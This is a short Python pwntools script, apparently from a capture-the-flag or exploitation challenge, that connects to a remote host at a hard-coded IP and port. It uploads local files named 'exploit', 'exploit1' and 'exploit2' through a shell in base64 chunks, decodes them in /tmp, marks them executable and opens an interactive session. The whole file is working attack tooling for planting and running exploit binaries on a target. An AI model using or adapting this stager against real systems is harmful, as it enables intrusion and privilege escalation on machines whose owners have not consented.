#!/usr/bin/env python3
import base64
import pwn
from pwn import context, process, log

context.log_level = 'info'

def run(cmd: bytes):
    p.sendlineafter(b"$ ", cmd)
    p.recvline()

def upload_file(filename) -> None:
    with open(filename, "rb") as f:
        payload = base64.b64encode(f.read()).decode()

    run('cd /tmp')

    log.info(f"Uploading {filename} ...")
    for i in range(0, len(payload), 512):
        log.info(f"Uploading... {i:x} / {len(payload):x}")
        chunk = payload[i:i+512]
        run(f'echo "{chunk}" >> b64exp')

    run(f'base64 -d b64exp > {filename}')
    run('rm b64exp')
    run(f'chmod +x {filename}')

p = pwn.remote("152.53.153.252", 5008)  # remote
# p = process("./run.sh")

upload_file("exploit")
upload_file("exploit1")
upload_file("exploit2")

p.interactive()
p.close()
